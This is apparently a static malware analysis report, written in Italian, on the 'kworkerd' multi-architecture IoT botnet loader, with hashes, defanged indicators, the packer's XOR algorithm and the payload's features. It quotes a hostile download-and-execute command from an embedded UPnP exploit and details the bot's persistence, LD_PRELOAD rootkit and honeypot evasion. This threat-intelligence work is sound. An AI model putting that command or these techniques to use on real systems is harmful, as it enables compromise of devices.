# 48 — HTTP: loader "kworkerd" multi-architettura

Analisi solo statica (2026-12-19): nessun campione eseguito, nessun server contattato.

## Campioni

| File | Dimensione | SHA-256 |
|---|---:|---|
| `573ef7cb6fe19705_http_xoew.sh` | 2454 B | `573ef7cb6fe197058c3c838f2c332c6e3fb51ef3ceebfc476f0d7d0682e3dff3` |
| `fc379b70bd305078_http_assets` | 1794 B | `fc379b70bd305078d74114e73db5cbb9e30fec7eaff2f1059e5849f4d0c18fbd` |
| `8abb2383d8799f9a_http_kworkerd-rcu` | 590832 B | `8abb2383d8799f9a90f17f457d974689211f6dcf4dacfdd61eba38b327891721` |

## `xoew.sh`

Sceglie `kworkerd-<suffisso>` in base a `uname -m` (15 varianti, con rilevamento dell'endianness per MIPS), cerca una cartella scrivibile (`/dev/shm`, `/tmp`, `/var/system`, `/mnt`, `/var/tmp`, `/run`, `/dev`), scarica il file come `.kworkerd-*` con `wget` o `curl` da `hxxp://torrents[.]st[.]narxz[.]dpdns[.]org:43963/assets`, lo avvia e **cancella sé stesso**. Un commento nello script ("Always re-download — if persistence triggered, the bot is dead") indica che esiste anche una persistenza lato binario.

## `assets` (1.794 B)

L'indice Apache della cartella `/assets/` del server, con data 2026-12-19 11:33: elenca le 14 build (da 134 KB a 591 KB). Abbiamo catturato solo `kworkerd-rcu` (MIPS little/big endian secondo lo script).

## `kworkerd-rcu` (590.832 B)

ELF MIPS **little endian** statico (corretto il 2026-12-22 con `file`; prima indicato big endian), **impacchettato** (entropia 8,0, nessun magic UPX). Non è UPX: il payload è stato poi **decifrato** (vedi «Aggiornamento 2026-12-22»). Stringhe visibili: `/var/tmp`, `/dev/shm`, `GCC 3.3.2 / 4.1.2`.

## IOC

`torrents[.]st[.]narxz[.]dpdns[.]org:43963`, file `.kworkerd-*`.

## Limiti

Funzione del binario (DDoS, miner, proxy) **non determinata**.

## Varianti 2026-12-20 / 21 (nuovo server)

| File | Dimensione | SHA-256 |
|---|---:|---|
| `fbc9bf5cc173929b_http_xwe.sh` | 2440 B | `fbc9bf5cc173929b3a34a242be2f82f34f8ca1cf048c51c4b24e879acc22ba4a` |
| `acc746f7fc1be6df_http_kworkerd-rcu` | 626384 B | `acc746f7fc1be6df887be92568df6a00a306da356d19cb531e48eeab94049720` |
| `ffa6a604094ca727_http_kworkerd-rcu` | 635792 B | `ffa6a604094ca727ecb54f07c258816a69c1e5b0669a9db5a2c6f55f2bb1579e` |
| `0c0c2c33de5b00a2_http_kworkerd-rcu` | 637904 B | `0c0c2c33de5b00a2b6ffc3485800551e3436f7d82e7d53bc519ae37a73225386` |
| `a7653e5da212a50e_http_filter` | 1794 B | `a7653e5da212a50ed63c455171995492c7d46fd1fc9e800e01b7d214fb37e6c0` |
| `15cb1938cfd591c8_http_filter` | 1794 B | `15cb1938cfd591c8f55352557394a851a33ac1eea063922e2c9a341014f15529` |
| `b6a7bbfe239df451_http_filter` | 1794 B | `b6a7bbfe239df4516926d2766dce1c00a7b207210bb64f60a9f894cb57c3e4de` |

- **`xwe.sh`** (2.440 B): stesso loader di `xoew.sh` ma con server **`78[.]154[.]103[.]33:14296`**, percorso `/filter` e un elenco più ampio di build (`kworkerd`, `-cgroup`, `-events`, `-irq`, `-irq-bal`, `-softirq`, `-blkcg`, `-rcu`, `-netns`, `-netns-rt`, `-writeback`, `-crypto`, `-scsi`, `-mm`; rileva anche l'endianness MIPS con `od`).
- **`filter`** (1.794 B, tre copie): indici HTML di `/filter/` del server (2026-12-20 11:26, 17:39 e 2026-12-21 03:14): le dimensioni dei file cambiano a ogni ricompilazione (`kworkerd` 155.680 → 157.092 → 157.084 B), il che indica sviluppo in corso.
- **`kworkerd-rcu`** (tre build MIPS: 626.384, 635.792 e 637.904 B): ELF MIPS statici e **impacchettati** (entropia ≥ 7,99); `upx -d` non li riconosce perché il packer è su misura. Decifrati il 2026-12-22 (vedi l'aggiornamento in fondo).

IOC: `78[.]154[.]103[.]33:14296`.

## Aggiornamento 2026-12-22: payload decifrato, nuova build e scanner
Analisi solo statica (2026-12-22): nessun campione eseguito, nessun server contattato.

| File | Dimensione | SHA-256 |
|---|---:|---|
| `475d6c7039314b8d_http_kworkerd-rcu` | 678500 B | `475d6c7039314b8dc8a4a29c5385e5f2eadeb7860e954f05a5bcaf6948bb98eb` |
| `0709b61780b97d23_http_filter` | 1794 B | `0709b61780b97d23ddeb043a31db37fe92a9d06aca4855c76eb65bc5515e958d` |

**Correzione.** Sopra le tre build `kworkerd-rcu` sono descritte come impacchettate e non analizzabili: il packer non è UPX ma uno **stub XOR su misura** (circa 7 KB di codice MIPS), e il payload si decifra staticamente.

**Algoritmo** (dallo stub `FUN_00400304`, riprodotto in `script/unpack_kworkerd.py`): chiave di 32 byte `key[k] = byte[0x1b98+k] XOR byte[0x1bb8+k]`; per il payload (a partire da `0x2034` oppure `0x1c14`, a seconda della build) `p[i] ^= ((i>>8)&0xff) ^ (i&0xff) ^ key[i mod 32]`. Lo stub, a runtime, scrive il risultato in un file (permessi `0700`) in `/var/tmp` o `/dev/shm` e lo esegue (`fork` + `exec`). **Nessun campione è stato eseguito:** abbiamo solo riprodotto il calcolo.

| Build impacchettata (16 hex) | Payload decifrato | SHA-256 del payload |
|---|---:|---|
| `0c0c2c33de5b00a2` | 627832 B | `2af2f14a53b78f6691449703933dfe5a1fc9c25745a109e505a032d266526b62` |
| `475d6c7039314b8d` | 668420 B | `f32c1e499ad58a6638bd13853b8ad80754f1718acc2c15fed59e7fcc9f36fa15` |
| `8abb2383d8799f9a` | 581816 B | `2f58609f1ffe74e01ca63803d66f8205dba8768b66345b91b0ea734449737aec` |
| `acc746f7fc1be6df` | 616300 B | `4e6469a22ecb0899fb9fe351063b275291aadeb185bacb3c36352d2a003d5430` |
| `ffa6a604094ca727` | 626776 B | `67fa61eadab6e0ecbee23e180e90cee2e2845e03761289b7e7105f8a8cf985bd` |

Tutti e cinque i payload sono ELF MIPS little endian statici e strippati. Conservati solo in locale (`chmod 400`), **non pubblicati**.

**Contenuto del payload** (da stringhe, dopo aver trovato le chiavi XOR `0x44` e `0x1b`; selezione conservata in un file locale non pubblicato):

- script di scaricamento incorporato con `FETCH_URL="http://78[.]154[.]103[.]33:14296/xwe.sh"` che deriva la cartella `…/filter/` e scarica la build giusta (stesso server di `xwe.sh` sopra);
- **scanner** con questi nomi: `dlink`, `gpon80`, `gpon443`, `hnap`, `huawei`, `jaws`, `realtek`, `thinkphp`, `tr064`, `zyxel`;
- metodi di attacco: `ackflood`, `ackrnd`, `dnsflood` (altri nomi non ricostruiti);
- rootkit userland tramite `LD_PRELOAD` con `libproc.so` e le variabili `RK_FILES`, `RK_PORTS`, `RK_PID` (nasconde file, porte e PID);
- persistenza in molti punti: `cron.d`, crontab, unit `systemd` con `.path`/`.timer`, `procd` (OpenWrt), `inetd.conf`, regole `udev`, `profile.d`, script di avvio con `nvram` e `bootcmd`, scrittura su `/dev/watchdog`;
- rilevamento di honeypot SSH (`HonSSH`, banner `SSH-2.0-CISCO_WLC`, `SSH-2.0-Go`, `russh_`) e SSDP (`M-SEARCH`, `239.255.255.250:1900`);
- elenco di `User-Agent` di browser veri usati per le richieste HTTP.

Gli stessi nomi di scanner compaiono nel bot ARM della cartella 56: possibile codice o kit condiviso (non provato).

**Generazioni.** Quattro payload su cinque (`0c0c2c33…`, `acc746f7…`, `ffa6a604…`, `475d6c70…`) hanno scanner e metodi di attacco sopra elencati. Il più vecchio (`8abb2383…`, 19 dicembre) contiene tra le stringhe cercate solo `tcpflood` e nessun nome di scanner, oltre a molte stringhe esadecimali lunghe (verosimilmente tabelle cifrate): è una versione precedente del bot, senza il modulo di scansione.

**Nuova build catturata:** `475d6c70…` (678.500 B), la più grande finora; il server ora pubblica 14 file in `/filter/` (indice `0709b617…`, 22 dicembre 2026), con `kworkerd-rcu` da 678.500 B (prima 590.832 B il 19 dicembre).

**Decompilazione.** `decompiled/kworkerd_payload_475d.c.xz` contiene le 1.110 funzioni del payload (libc statica inclusa; senza simboli non è stato possibile separare il codice applicativo) e `…indice_funzioni.tsv` l'elenco. Le stringhe sono offuscate con XOR a chiave singola: nel `.c` appaiono come costanti.

**IOC aggiuntivo:** nessuno nuovo (il server `78[.]154[.]103[.]33:14296` era già noto).

## Aggiornamento 2026-12-26: nuovo server dei payload `78[.]154[.]103[.]9:13751`

Analisi solo statica (2026-12-28): nessun campione eseguito, nessun server contattato.

| File | Dimensione | SHA-256 |
|---|---:|---|
| `65391f2332d27777_http_kworkerd-rcu` | 708804 B | `65391f2332d27777d60a9ee3c4de4d179504d29953e9de7401b667eb0f7a8c88` |
| `eb791b3d3b4508b5_http_panel.sh` | 2436 B | `eb791b3d3b4508b556c8bb0b01e9387cf0a7e00c4a8bd26c259453a13bd71be2` |
| `1edeb2329f5763d4_http_dns` | 1900 B | `1edeb2329f5763d4728676b825277a5cc15154b770c88f4c373419951577631c` |

- **`http_panel.sh`** (2.436 B): installatore con `SRV="http://78[.]154[.]103[.]9:13751/dns"`; sceglie il nome della build da `uname -m` (`kworkerd` x86-64, `-cgroup` i486, `-events` x86, `-irq` ARMv4, `-irq-bal` ARMv5, `-softirq` ARMv6, `-blkcg` ARMv7/AArch64, `-rcu` MIPS little endian, `-netns`/`-netns-rt` MIPS big endian, `-writeback` PowerPC, `-crypto` SH4, `-scsi` m68k, `-mm` SPARC), la riscarica sempre (commento: "se la persistenza scatta, il bot è morto"), la salva nascosta (`.<nome>`) in `/dev/shm`, `/tmp`, `/var/system`, `/mnt`, `/var/tmp`, `/run` o `/dev`, la esegue e cancella lo script.
- **`http_dns`** (1.900 B): indice di directory del server (`/dns/`, aperto) con le 14 build e le dimensioni (2026-12-25 14:25–14:26): `kworkerd` 168.564, `-blkcg` 476.620, `-cgroup` 152.668, `-crypto` 428.696, `-events` 155.760, `-irq` 489.956, `-irq-bal` 486.148, `-mm` 488.520, `-netns` 703.748, `-netns-rt` 666.852, `-rcu` 708.804, `-scsi` 470.660, `-softirq` 502.440, `-writeback` 477.892 byte.
- **`65391f23…_http_kworkerd-rcu`** (708.804 B, MIPS little endian): stesso packer XOR delle altre build (payload a `0x2034`, 698.720 B), payload decifrato `8fc279b61de8ae74…` (ELF MIPS32 LE statico, (file locale non pubblicato), solo locale). Con XOR `0xd4` compare `http://78[.]154[.]103[.]9:13751/panel.sh`; gli scanner `hnap` e `zyxel` e i flood `ackflood`, `dnsflood`, `tcpflood` sono presenti come nelle build precedenti; il payload contiene anche l'exploit **UPnP `AddPortMapping`** (descrizione "syncthing") con comando `cd /var; rm -rf nig; wget %s -O- | sh` — lo stesso vettore Realtek già visto in YBot (cartella 56).
- Il server precedente della cartella (`78[.]154[.]103[.]33:14296`, script `xwe.sh`) è sostituito da questo host nella stessa sottorete `/24`.

Decompilato: `decompiled/kworkerd_payload_65391f.c.xz` (1.171 funzioni, incluse quelle della libc statica) e relativo indice.

IOC: `78[.]154[.]103[.]9:13751`, percorsi `/dns/kworkerd*`, `/panel.sh`.
